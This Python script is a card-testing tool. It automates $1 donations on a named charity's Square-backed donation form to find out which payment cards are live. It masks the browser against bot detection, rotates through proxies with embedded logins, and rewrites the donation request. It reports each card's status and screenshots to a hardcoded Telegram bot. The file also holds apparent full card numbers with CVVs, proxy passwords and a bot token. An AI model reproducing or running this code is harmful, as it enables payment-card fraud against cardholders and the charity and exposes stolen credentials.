#!/usr/bin/env python3
# ============================================================
#  sq_fast.py — v7.3 — 11 fast proxies + 4 cards test
# ============================================================

import re, time, json, sys, asyncio, os
import httpx
from playwright.async_api import async_playwright

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

SQUARE_URL = "https://www.andrewscenter.com/donate/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

FAST_PROXIES = [
    "181.177.75.83:8800:213287:jP3gx6hBPhN",
    "175.29.135.7:5433:5K05CT880J2D:VE1MSDRGFDZB",
    "uk-free-proxy.g-w.info:59782:meetthejack:8ohlsid7hlPenEdsAbQ",
    "175.29.133.8:5433:799JRELTBPAE:F7BQ7D3EQSQA",
    "181.177.72.155:8800:213287:jP3gx6hBPhN",
    "181.177.72.113:8800:213287:jP3gx6hBPhN",
    "154.9.131.106:45378:matwilland:T68DKKgz7c",
    "23.188.208.26:58049:MamunBoss:Update_Verizon",
    "179.61.252.128:21300:bryanmopo45082:LybCY3F32",
    "181.177.75.131:8800:213287:jP3gx6hBPhN",
    "9.236.133.23:45765:valorbotP818i:iTR3ZMI5Efw6",
]

_proxy_idx = 0
_bad_proxies = set()
RETRY_ON_PROXY_FAIL = 3


def log(msg):
    print(f"[SQ] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def tg_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as c:
            with open(path, "rb") as f:
                await c.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                    files={"photo": f},
                )
    except Exception as e:
        log(f"tg_photo err: {e}")


async def screenshot(page, label):
    try:
        path = f"/tmp/sq_{label}_{int(time.time())}.png"
        await page.screenshot(path=path, full_page=False)
        log(f"📸 screenshot: {path}")
        await tg_photo(path, f"📸 {label}")
        try:
            os.remove(path)
        except Exception:
            pass
    except Exception as e:
        log(f"screenshot err: {e}")


def parse_proxy_str(s):
    parts = s.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return {"host": host, "port": port, "user": user, "pw": pw,
                "url": f"http://{user}:{pw}@{host}:{port}"}
    elif len(parts) == 2:
        host, port = parts
        return {"host": host, "port": port, "user": None, "pw": None,
                "url": f"http://{host}:{port}"}
    return None


def to_playwright_proxy(p):
    cfg = {"server": f"http://{p['host']}:{p['port']}"}
    if p.get("user"):
        cfg["username"] = p["user"]
        cfg["password"] = p["pw"]
    return cfg


def next_proxy():
    global _proxy_idx
    for _ in range(len(FAST_PROXIES)):
        s = FAST_PROXIES[_proxy_idx % len(FAST_PROXIES)]
        _proxy_idx += 1
        if s in _bad_proxies:
            continue
        p = parse_proxy_str(s)
        if p:
            return s, p
    _bad_proxies.clear()
    s = FAST_PROXIES[_proxy_idx % len(FAST_PROXIES)]
    _proxy_idx += 1
    return s, parse_proxy_str(s)


def mark_proxy_bad(s):
    if s:
        _bad_proxies.add(s)
        log(f"marked bad: {s.split(':')[0]}:{s.split(':')[1]} (total bad: {len(_bad_proxies)})")


class ProxyFail(Exception):
    pass


async def _wait_frame(page, url_part, timeout_s, poll_ms=120):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for f in page.frames:
            if url_part in (f.url or ""):
                return f
        await page.wait_for_timeout(poll_ms)
    return None


async def _wait_child_frame(frame, name_part, timeout_s, poll_ms=120):
    deadline = time.time() + timeout_s
    np = name_part.lower()
    while time.time() < deadline:
        for f in frame.child_frames:
            n = ((f.name or "") + " " + (f.url or "")).lower()
            if np in n:
                return f
        await frame.wait_for_timeout(poll_ms)
    return None


async def _fill_fast(frame, selector, value):
    try:
        return await frame.evaluate("""([sel, val]) => {
            const el = document.querySelector(sel);
            if (!el) return false;
            try {
                const desc = Object.getOwnPropertyDescriptor(
                    window.HTMLInputElement.prototype, 'value');
                if (desc && desc.set) desc.set.call(el, val);
                else el.value = val;
                if (el._valueTracker && el._valueTracker.setValue) {
                    el._valueTracker.setValue('');
                } else if (el._valueTracker && el._valueTracker.set) {
                    el._valueTracker.set('');
                }
            } catch(e) { el.value = val; }
            el.dispatchEvent(new Event('input', {bubbles: true}));
            el.dispatchEvent(new Event('change', {bubbles: true}));
            el.dispatchEvent(new Event('blur', {bubbles: true}));
            return true;
        }""", [selector, value])
    except Exception:
        return False


async def _click_with_wait(frame, selectors, timeout_s=6.0, poll_s=0.15):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.count() > 0:
                    try:
                        await loc.click(timeout=1500, force=True)
                        return True
                    except Exception:
                        pass
            except Exception:
                continue
        await asyncio.sleep(poll_s)
    return False


async def wait_donate_button(frame, timeout_s=10.0):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for sel in ['button[type="submit"]:has-text("Donate now")',
                    'button:has-text("Donate now")',
                    'button[type="submit"]']:
            try:
                loc = frame.locator(sel).first
                if await loc.count() > 0:
                    try:
                        txt = (await loc.inner_text()).strip().lower()
                    except Exception:
                        txt = ""
                    if 'donate' in txt or 'submit' in txt or not txt:
                        return loc
            except Exception:
                continue
        await asyncio.sleep(0.15)
    return None


STEP2_COND = """() => {
    const steps = document.querySelectorAll('.givewp-donation-form__step');
    for (const s of steps) {
        if (s.className.includes('--visible') && !s.className.includes('--start')) {
            if (s.querySelector('input[name="firstName"]')) return true;
        }
    }
    return false;
}"""

STEP3_COND = """() => {
    const steps = document.querySelectorAll('.givewp-donation-form__step');
    for (const s of steps) {
        if (s.className.includes('--visible')) {
            if (s.querySelector('input[name="address1"]')) return true;
        }
    }
    return false;
}"""


async def check_square_fast(card_full, debug=False, target_url=SQUARE_URL,
                            proxy_dict=None, tg_updates=True):
    t_start = time.time()
    timings = {}
    result = {"ok": False, "status": "ERROR", "message": "",
              "card": card_full, "elapsed": 0.0, "timings": timings}

    parts = card_full.replace("/", "|").split("|")
    if len(parts) < 4:
        result["message"] = "invalid card format"
        result["elapsed"] = round(time.time() - t_start, 2)
        return result
    cn, em, ey, cv = (p.strip() for p in parts[:4])
    exp_str = f"{int(em):02d}/{str(ey)[-2:]}"

    first_name, last_name, email = "Brop", "Wafa", "wafabro657@gmail.com"
    address1, address2 = "W23 W 236th Ave", "Kensington Gardens"
    city, state, zip_code = "Schneider", "CA", "90011"
    amount = "1"

    async def _t(label, t0, extra=""):
        dt = round(time.time() - t0, 2)
        timings[label] = dt
        line = f"⏱ {label}: {dt}s {extra}".strip()
        log(line)
        if tg_updates and dt > 2:
            await tg(line)

    if tg_updates:
        await tg(f"🚀 square check v7.3\ncard: {card_full}\nproxy: {proxy_dict['server'] if proxy_dict else 'direct'}")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--window-size=540,1170"],
        )
        try:
            ctx_kwargs = dict(
                user_agent=UA, viewport={"width": 540, "height": 1170},
                locale="en-US", timezone_id="America/New_York",
                device_scale_factor=2, is_mobile=True, has_touch=True,
                ignore_https_errors=True,
            )
            if proxy_dict:
                ctx_kwargs["proxy"] = proxy_dict
            ctx = await browser.new_context(**ctx_kwargs)
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
            """)
            page = await ctx.new_page()

            captured = {"nonce": None, "nonce_request": None, "nonce_response": None}
            response_data = {"checkout_response": None}
            console_logs = []

            def on_console(msg):
                try:
                    if msg.type in ("error", "warning"):
                        console_logs.append(f"[{msg.type}] {msg.text[:300]}")
                except Exception:
                    pass
            page.on("console", on_console)

            async def on_request(req):
                if "pci-connect.squareup.com" in req.url and "card-nonce" in req.url:
                    try:
                        post = req.post_data
                        if post:
                            captured["nonce_request"] = post[:3000]
                    except Exception: pass

            async def on_response(resp):
                try:
                    if "pci-connect.squareup.com" in resp.url and "card-nonce" in resp.url:
                        txt = await resp.text()
                        captured["nonce_response"] = txt[:2000]
                        try:
                            j = json.loads(txt)
                            if j.get("card_nonce"):
                                captured["nonce"] = j["card_nonce"]
                                log(f"✓ card_nonce: {j['card_nonce'][:40]}")
                        except Exception:
                            pass
                    if "givewp-route=donate" in resp.url:
                        response_data["checkout_response"] = await resp.text()
                except Exception: pass

            async def intercept_donate(route):
                request = route.request
                if "givewp-route=donate" in request.url and request.method == "POST":
                    pd = request.post_data or ""
                    mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                    mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                    mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                    mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                    await route.continue_(post_data=mod if mod != pd else pd)
                else:
                    await route.continue_()

            page.on("request", on_request)
            page.on("response", on_response)
            await ctx.route("**/*givewp-route=donate*", intercept_donate)

            # goto
            t0 = time.time()
            try:
                await page.goto(target_url, wait_until="domcontentloaded", timeout=45_000)
            except Exception as e:
                es = str(e).lower()
                if any(k in es for k in ("proxy", "timeout", "timed out", "net::err",
                                         "connection", "econnrefused", "err_tunnel")):
                    raise ProxyFail(f"goto: {str(e)[:100]}")
                raise
            await _t("goto", t0)

            # iframe
            t0 = time.time()
            give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 10)
            if not give_frame:
                try:
                    await page.reload(wait_until="domcontentloaded", timeout=45_000)
                except Exception as e:
                    raise ProxyFail(f"reload: {str(e)[:100]}")
                give_frame = await _wait_frame(page, "givewp-route=donation-form-view", 12)
            await _t("iframe", t0, extra=f"(found={bool(give_frame)})")
            if not give_frame:
                await screenshot(page, "iframe_fail")
                raise ProxyFail("iframe not found after reload")

            # one_time
            t0 = time.time()
            one_time_selected = False
            for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                        'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                        'li:has-text("One Time")', '[data-value="one-time"]',
                        'input[value="one-time"]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        try:
                            cls = (await loc.get_attribute("class")) or ""
                            aria = (await loc.get_attribute("aria-checked")) or ""
                            if "active" in cls.lower() or aria == "true":
                                one_time_selected = True
                                break
                        except Exception:
                            pass
                        await loc.click(timeout=2000, force=True)
                        await give_frame.wait_for_timeout(200)
                        one_time_selected = True
                        break
                except Exception: continue
            await _t("one_time", t0)

            # amount
            t0 = time.time()
            for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                if await _fill_fast(give_frame, sel, amount):
                    break
            await _t("amount", t0)

            # donate
            t0 = time.time()
            donate_btn = await wait_donate_button(give_frame, 10.0)
            donate_clicked = False
            if donate_btn:
                try:
                    await donate_btn.scroll_into_view_if_needed()
                    await donate_btn.click(timeout=4000, force=True)
                    donate_clicked = True
                except Exception as e:
                    log(f"donate click err: {str(e)[:80]}")
            await _t("donate_click", t0, extra=f"(ok={donate_clicked})")
            if not donate_clicked:
                await screenshot(page, "donate_fail")
                result["message"] = "donate click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # step2
            t0 = time.time()
            step2_ok = False
            try:
                await give_frame.wait_for_function(STEP2_COND, timeout=10_000, polling=100)
                step2_ok = True
            except Exception: pass
            await _t("step2_wait", t0, extra=f"(ok={step2_ok})")
            if not step2_ok:
                await screenshot(page, "step2_fail")
                result["message"] = "step2 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # name/email
            t0 = time.time()
            for sel, val in [('input[name="firstName"]', first_name),
                             ('input[name="lastName"]', last_name),
                             ('input[name="email"]', email)]:
                await _fill_fast(give_frame, sel, val)
            await _t("name_fill", t0)

            # continue
            t0 = time.time()
            cont_clicked = await _click_with_wait(
                give_frame,
                ['button[type="submit"]:has-text("Continue")',
                 'button:has-text("Continue")'],
                timeout_s=6.0,
            )
            await _t("continue_click", t0, extra=f"(ok={cont_clicked})")
            if not cont_clicked:
                await screenshot(page, "continue_fail")
                result["message"] = "continue click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # step3
            t0 = time.time()
            step3_ok = False
            try:
                await give_frame.wait_for_function(STEP3_COND, timeout=10_000, polling=100)
                step3_ok = True
            except Exception:
                try:
                    for sel, val in [('input[name="firstName"]', first_name),
                                     ('input[name="lastName"]', last_name),
                                     ('input[name="email"]', email)]:
                        await _fill_fast(give_frame, sel, val)
                    await _click_with_wait(
                        give_frame,
                        ['button[type="submit"]:has-text("Continue")',
                         'button:has-text("Continue")'],
                        timeout_s=4.0,
                    )
                    await give_frame.wait_for_function(STEP3_COND, timeout=8_000, polling=100)
                    step3_ok = True
                except Exception: pass
            await _t("step3_wait", t0, extra=f"(ok={step3_ok})")
            if not step3_ok:
                await screenshot(page, "step3_fail")
                result["message"] = "step3 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # address
            t0 = time.time()
            try:
                await give_frame.select_option('select[name="country"]', "US", timeout=4000)
            except Exception as e:
                log(f"country select err: {e}")
            try:
                await give_frame.wait_for_function("""() => {
                    const s = document.querySelector('select[name="state"]');
                    return s && s.options && s.options.length > 2;
                }""", timeout=4000, polling=100)
            except Exception as e:
                log(f"state options wait err: {e}")
            for sel, val in [('input[name="address1"]', address1),
                             ('input[name="address2"]', address2),
                             ('input[name="city"]', city),
                             ('input[name="zip"]', zip_code)]:
                await _fill_fast(give_frame, sel, val)

            state_selected = False
            for sel in ['select[name="state"]', 'select[autocomplete="address-level1"]']:
                try:
                    s = give_frame.locator(sel).first
                    if await s.count() > 0:
                        await s.select_option(state, timeout=4000)
                        state_selected = True
                        break
                except Exception as e:
                    log(f"state select err ({sel}): {str(e)[:80]}")

            clicked_square = False
            for sel in ['input#square', 'label[for="square"]',
                        'label:has-text("Credit Card")',
                        'div:has-text("Donate with Credit Card")']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        await loc.click(timeout=2500, force=True)
                        clicked_square = True
                        break
                except Exception as e:
                    log(f"square click err ({sel}): {str(e)[:60]}")
            if not clicked_square:
                try:
                    await give_frame.check('input#square', timeout=2500)
                except Exception as e:
                    log(f"square radio err: {e}")

            await _t("address_fill", t0)

            # card iframe
            t0 = time.time()
            card_frame = await _wait_child_frame(give_frame, "single-card", 8, poll_ms=120)
            await _t("card_iframe", t0, extra=f"(found={bool(card_frame)})")
            if not card_frame:
                await screenshot(page, "card_iframe_fail")
                result["message"] = "card iframe not found"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # card fill — slightly faster
            t0 = time.time()

            async def type_card(selectors, value, delay=80):
                for sel in selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await card_frame.wait_for_timeout(200)
                            await page.keyboard.press("Control+A")
                            await page.keyboard.press("Delete")
                            await card_frame.wait_for_timeout(150)
                            await page.keyboard.type(value, delay=delay)
                            await card_frame.wait_for_timeout(200)
                            await page.keyboard.press("Tab")
                            await card_frame.wait_for_timeout(500)
                            return True
                    except Exception as e:
                        log(f"type_card {sel}: {str(e)[:60]}")
                        continue
                return False

            ok1 = await type_card(['#cardNumber', 'input[name="cardNumber"]'], cn)
            ok2 = await type_card(['#expirationDate', 'input[name="expirationDate"]'], exp_str)
            ok3 = await type_card(['#cvv', 'input[name="cvv"]'], cv)
            log(f"card fill: number={ok1} exp={ok2} cvv={ok3}")

            await card_frame.wait_for_timeout(600)
            ok4 = await type_card(['#postalCode', 'input[name="postalCode"]', 'input[name="postal_code"]',
                                   'input[autocomplete="postal-code"]', 'input[placeholder*="postal" i]',
                                   'input[placeholder*="zip" i]', 'input[id*="postal" i]', 'input[id*="zip" i]'],
                                  zip_code)
            log(f"card fill postal={ok4}")
            await _t("card_type", t0)

            await page.wait_for_timeout(1200)

            # submit
            t0 = time.time()
            submitted = await _click_with_wait(
                give_frame,
                ['button[type="submit"]:has-text("Donate now")',
                 'button:has-text("Donate now")',
                 'button[type="submit"]'],
                timeout_s=6.0,
            )
            await _t("submit", t0, extra=f"(ok={submitted})")
            if not submitted:
                await screenshot(page, "submit_fail")
                result["message"] = "submit failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            # response
            t0 = time.time()
            deadline = time.time() + 45
            while time.time() < deadline:
                if response_data["checkout_response"]:
                    break
                await asyncio.sleep(0.2)
            await _t("response_wait", t0,
                     extra=f"(got={'yes' if response_data['checkout_response'] else 'no'}, nonce={'yes' if captured['nonce'] else 'no'})")

            # parse
            if response_data["checkout_response"]:
                try:
                    j = json.loads(response_data["checkout_response"])
                    if j.get("type") == "redirect":
                        rurl = str(j.get("data", {}).get("redirectUrl", ""))
                        if "confirmation-receipt" in rurl:
                            rid = rurl.split("receipt-id=")[-1][:16] if "receipt-id=" in rurl else ""
                            result.update({"ok": True, "status": "CHARGE",
                                           "message": f"CHARGE 1.00$ (receipt: {rid})",
                                           "redirect_url": rurl})
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": f"redirect: {rurl[:100]}"})
                    else:
                        data = j.get("data", {})
                        errs = data.get("errors", {})
                        err_inner = errs.get("errors", {})
                        if err_inner:
                            for code, msgs in err_inner.items():
                                msg = msgs[0] if isinstance(msgs, list) and msgs else str(msgs)
                                im = re.search(r"'([A-Z_]+)'", msg)
                                ic = im.group(1) if im else code
                                ic_up = str(ic).upper()
                                msg_up = str(msg).upper()
                                if "INSUFFICIENT" in ic_up or "INSUFFICIENT_FUNDS" in msg_up:
                                    result.update({"ok": True, "status": "LIVE",
                                                   "message": "INSUFFICIENT_FUNDS",
                                                   "error_code": ic, "detail": msg})
                                else:
                                    result.update({"ok": False, "status": "DECLINED",
                                                   "message": ic, "error_code": ic, "detail": msg})
                                break
                        else:
                            result.update({"ok": False, "status": "DECLINED",
                                           "message": str(data)[:200] or "unknown"})
                except Exception as e:
                    result.update({"ok": False, "status": "DECLINED",
                                   "message": f"parse error: {e}"})
            else:
                await screenshot(page, "no_response_fail")
                if tg_updates:
                    console_str = "\n".join(console_logs[-10:])[:1000] if console_logs else "no console errors"
                    await tg(
                        f"❌ no response\nconsole: {console_str}\nnonce: {'yes' if captured['nonce'] else 'no'}"
                    )
                result.update({"ok": False, "status": "DECLINED",
                               "message": "no response captured"})

            result["elapsed"] = round(time.time() - t_start, 2)
            if tg_updates:
                emoji = {"CHARGE": "🔥", "LIVE": "💵", "DECLINED": "❌"}.get(result["status"], "?")
                await tg(f"{emoji} square result\ncard: {card_full}\nstatus: {result['status']}\nmsg: {result['message']}\ntotal: {result['elapsed']}s")
            return result
        finally:
            try: await browser.close()
            except Exception: pass


async def check_with_rotation(card_full, tg_updates=True):
    last = None
    for attempt in range(1, RETRY_ON_PROXY_FAIL + 1):
        pstr, p = next_proxy()
        log(f"attempt {attempt}/{RETRY_ON_PROXY_FAIL} — proxy {pstr.split(':')[0]}:{pstr.split(':')[1]}")
        if tg_updates:
            await tg(f"🌐 attempt {attempt} proxy {pstr.split(':')[0]}:{pstr.split(':')[1]}")
        try:
            res = await check_square_fast(card_full, proxy_dict=to_playwright_proxy(p),
                                          tg_updates=tg_updates)
            return res
        except ProxyFail as e:
            log(f"proxy fail: {e}")
            mark_proxy_bad(pstr)
            last = {"ok": False, "status": "ERROR", "message": f"proxy fail: {str(e)[:100]}",
                    "card": card_full, "elapsed": 0.0, "timings": {}}
            continue
        except Exception as e:
            log(f"attempt {attempt} exc: {type(e).__name__}: {e}")
            last = {"ok": False, "status": "ERROR", "message": f"{type(e).__name__}: {str(e)[:100]}",
                    "card": card_full, "elapsed": 0.0, "timings": {}}
            continue
    return last or {"ok": False, "status": "ERROR", "message": "all attempts failed",
                    "card": card_full, "elapsed": 0.0, "timings": {}}


CARDS = [
    "5168156052016679|06|2029|344",
    "4628450031312573|11|2030|389",
    "5124210050752273|12|2028|124",
    "5219914615860267|09|2030|511",
]


async def main():
    cards = CARDS
    if len(sys.argv) > 1:
        cards = [sys.argv[1]]
    results = []
    for i, card in enumerate(cards, 1):
        await tg(f"🚀 [card {i}/{len(cards)}] {card}")
        try:
            res = await check_with_rotation(card, tg_updates=True)
        except Exception as e:
            log(f"card {i} exc: {type(e).__name__}: {e}")
            res = {"ok": False, "status": "ERROR", "message": f"{type(e).__name__}: {str(e)[:100]}",
                   "card": card, "elapsed": 0.0, "timings": {}}
        results.append((card[-4:], res))
        emoji = {"CHARGE": "🔥", "LIVE": "💵", "DECLINED": "❌"}.get(res.get("status"), "?")
        await tg(f"{emoji} {card} → {res.get('status')} | {res.get('message')} | {res.get('elapsed')}s")
        print(f"\n[RESULT {i}] {res['status']} | {res['message']} | {res['elapsed']}s", flush=True)
        for k, v in sorted(res.get("timings", {}).items(), key=lambda x: -x[1]):
            print(f"   {k}: {v}s", flush=True)
        if i < len(cards):
            await asyncio.sleep(2)

    summary_lines = ["=== FINAL SUMMARY ==="]
    for l4, r in results:
        summary_lines.append(f"• {l4}: {r.get('status')} | {r.get('message')} | {r.get('elapsed')}s")
    summary = "\n".join(summary_lines)
    log(summary)
    await tg(summary)


if __name__ == "__main__":
    asyncio.run(main())
